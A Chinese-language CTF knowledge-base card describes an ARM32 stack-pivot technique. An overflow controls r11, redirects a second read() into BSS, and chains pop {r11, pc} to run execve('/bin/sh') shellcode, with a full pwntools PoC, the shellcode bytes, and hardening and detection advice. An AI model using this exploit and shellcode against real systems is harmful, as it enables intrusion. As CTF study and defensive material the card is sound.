---
id: binary-pwn-stack-arm32-r11-read-bss-pivot-shellcode
title: ARM32 栈迁移：read 缓冲区与函数尾声 SP 同源 r11，两跳 pop {r11, pc} 把假栈帧写进 BSS 并执行 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: arm32-r11-derived-read-buffer-sp-bss-pivot
tags:
- pwn
- arm
- arm32
- stack-overflow
- stack-pivot
- bss
- ret2shellcode
- qemu
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1039
  verified_at: '2026-12-10T10:38:59+08:00'
  notes: 已对照原文与图 07/08 核对：main buf[36]、read(0,buf,0x100)、尾声 SUB SP,R11,#4;POP{R11,PC}，read 目标地址由 r11 派生；两轮 payload（0x24 填充+pop_r11_pc+bss+0x24+read_addr；0x24 填充+pop_r11_pc+(bss+0x30)*2+28 字节 Thumb shellcode）与原文 exp 一致，地址 0x105A8/0x105D8/bss=0x21244 核对无误；BSS 可执行前提已加不可默认照抄的警示；未实际复现
url: /docs/binary/pwn/stack/binary-pwn-stack-arm32-r11-read-bss-pivot-shellcode/
draft: false
kb_aliases:
- ARM32 栈迁移
- r11 栈迁移
- 'SUB SP, R11, #4'
- pop {r11, pc}
- ARM read fp 相对缓冲区
- BSS shellcode
- qemu-arm ret2shellcode
---

## 一句话结论

ARM32 程序若 `read` 的缓冲区地址由帧指针 `r11`（`fp`）派生，且函数尾声是 `sub sp, r11, #4; pop {r11, pc}`，则覆盖返回地址后只需两跳 `pop {r11, pc}`：第一跳把 `r11` 设为「BSS+偏移」并返回 `read` 调用点，让第二轮 `read` 把假栈帧写进 BSS；函数尾声再以被控的 `r11` 重设 `sp`，从 BSS 假栈帧里弹出下一跳 `pop {r11, pc}`，最终 `pc` 落到 BSS 中的 shellcode——栈与执行流同时迁到 BSS。

## 原理

- **r11 的双重角色**：本例 `main` 的 `char buf[36]` 位于 `r11` 相对负偏移处，`read(0, buf, 0x100)` 的目标地址由 `r11` 算出；函数尾声 `sub sp, r11, #4; pop {r11, pc}` 又把 `sp` 直接设为 `r11-4`，即出栈位置也由 `r11` 决定。
- **第一跳**：溢出 payload 为 `0x24 填充 + pop_r11_pc + (bss+0x24) + read入口`。尾声先弹掉最后的填充、把 `pc` 置为 `pop {r11, pc}` gadget；gadget 从栈上取 `r11=bss+0x24`、`pc=read入口`，二次进入函数中段的 `bl read`：
  - 此时 `read` 缓冲区 = `r11 - 0x24 = bss`，第二轮输入被写进 BSS；
  - `read` 返回后函数继续走到尾声，`sp = r11 - 4 = bss+0x20`。
- **第二跳**：第二轮 payload 在 BSS 上布置 `0x24 字节填充 + pop_r11_pc + (bss+0x30) + (bss+0x30) + shellcode`。尾声 `pop {r11, pc}` 从 `bss+0x20`/`bss+0x24` 弹出 `r11=填充值、pc=pop_r11_pc`；gadget 再从 `bss+0x28`/`bss+0x2c` 弹出 `r11=bss+0x30`、`pc=bss+0x30`——控制流跳到紧随其后的 shellcode。
- **为什么成立**：ARM 的函数返回用 `pop {r11, pc}`（`pc` 直接从栈取），而这里的 `sp` 不是原有栈顶、是由 `r11` 计算的；只要能控制 `r11` 并让函数主体再执行一次 `read`，就能把「下一段栈」写到任意可写地址，等价于 `leave; ret` 迁移，只是寄存器/指令形态不同。
- **BSS 可执行前提**：本例在 BSS 上直接执行了 28 字节 Thumb `execve("/bin/sh")` shellcode，说明该题（qemu-arm 用户态下）BSS 段可执行；原文未查明是题目编译选项还是 qemu 行为，换题须先用 `readelf -l`/checksec 与实测确认，不可默认。

## 触发条件

- ARM32（`arm-32-little`）ELF，非 PIE（BSS 地址固定），存在能覆盖到保存 `LR`/返回地址的栈溢出（本例 `read(0, buf, 0x100)` 写入 36 字节缓冲区，偏移 0x24）。
- 溢出所在函数（或其返回后的执行路径）中，`read` 缓冲区地址由 `r11` 派生，且尾声为 `sub sp, r11, #4; pop {r11, pc}`（或等价的 `mov sp, r11` 再弹栈）。
- 程序含可用的 `pop {r11, pc}` gadget，且能返回到 `read` 调用点重复读取。
- BSS 可写且可执行（原文实测可执行；需按目标确认），或迁移后用 ROP 代替 shellcode。

## 利用步骤

1. 反汇编确认缓冲区到保存返回槽的偏移（本例 0x24）、`read` 缓冲区与 `r11` 的关系、尾声 `sub sp, r11, #4; pop {r11, pc}`，以及可重返的 `read` 调用点地址。
2. 找 `pop {r11, pc}` gadget（本例 0x105d8），确认 BSS 可写地址。
3. 第一轮 payload：`b'a'*0x24 + p32(pop_r11_pc) + p32(bss+0x24) + p32(read_addr)`，使再次进入 `read` 时缓冲区落在 BSS、尾声 `sp` 落在 `bss+0x20`。
4. 第二轮 payload：`b'\x00'*0x24 + p32(pop_r11_pc) + p32(bss+0x30)*2 + shellcode`，其中第二跳 gadget 把 `pc` 置到 shellcode 起始。
5. 交互验证：`shell` 后执行 `cat flag`；若崩溃，用 `gdb-multiarch`（`set architecture arm`、`target remote :1234`）核对两跳后 `sp`/`r11`/`pc` 落点与偏移。

## PoC

原文某题骨架（地址为该题固定值，换题重新定位；shellcode 为 28 字节 Thumb execve）：

```python
from pwn import *
context(os='linux', arch='arm', log_level='debug')
p = process(["qemu-arm", "-L", "/usr/arm-linux-gnueabi", "./pwn"])

bss        = 0x21044 + 0x200   # 题目 BSS 可写区
read_addr  = 0x105A8           # 函数中段 bl read 调用点
pop_r11_pc = 0x105D8           # pop {r11, pc}

# 第一跳：r11 = bss+0x24，返回 read 调用点，第二段写入 bss
p.send(b'a'*0x24 + p32(pop_r11_pc) + p32(bss+0x24) + p32(read_addr))

# 第二段：假栈帧 + shellcode（shellcode 从 bss+0x30 开始）
shellcode = (b"\x01\x30\x8f\xe2\x13\xff\x2f\xe1\x02\xa0\x49\x40"
             b"\x52\x40\xc2\x71\x0b\x27\x01\xdf\x2f\x62\x69\x6e\x2f\x73\x68\x78")
p.send(b'\x00'*0x24 + p32(pop_r11_pc) + p32(bss+0x30)*2 + shellcode)
p.interactive()
```

调试提示：两跳之后 `sp` 应指向 BSS 内假栈帧，`pc` 应等于 `bss+0x30`。

## 变体与关联

- 变体：x86-64 上用 `leave; ret` 的两轮 `read` 接力实现同类 BSS 迁移，见 [[binary-pwn-stack-0x10-two-round-read-relay-bss-pivot]]；直接 `leave; ret` 迁 BSS 见 [[binary-pwn-stack-pivot-leave-ret-bss]]。
- 变体：无 r11 衍生关系、但能把 shellcode 搬进 RWX BSS 再 `ret` 过去，见 [[binary-pwn-stack-ret2shellcode-rwx-bss-strncpy-self-copy]]；Hexagon 的 FP 驱动 `dealloc_return` 迁移见 [[binary-pwn-stack-hexagon-qemu-fp-pivot-dealloc-return]]。
- 关联：AArch64 同类题（本批原文另一例题）中程序自带 `read(0, bss, 0x200)`，溢出后可直接返回 BSS 执行 shellcode，同样以 BSS 可执行为前提；因机理更弱且原文未查清可执行原因，未单独建卡。
- 关联：ARM32 基础 ret2win / qemu 调试见 [[binary-pwn-stack-arm32-ret2win-backdoor-qemu]]、[[code-analysis-dynamic-debugging-heterogeneous-arch-qemu-gdb-multiarch]]。

## 检测与防御

- 加固：开启栈 canary、PIE 与 NX（确保 BSS 不可执行）；`read` 长度严格等于缓冲区大小，避免 `r11` 相对写。
- 加固：编译时避免「缓冲区基址与栈恢复都取自同一帧指针」的代码形态；ARMv8.5+ BTI/PAC 提高弹栈劫持门槛。
- 检测（分析侧）：函数尾声是 `sub sp, r11, #4; pop {r11, pc}` 且 `read` 目标由 `r11` 派生，是可迁移候选签名；栈上出现「gadget 地址 + BSS 地址 + 函数内 read 调用点」三连为典型第一跳。
- 检测（运行时）：`sp` 从正常栈区跳到 `.bss` 且随后执行其中的数据字节，属明确异常；BSS 出现可执行页违反 W^X。
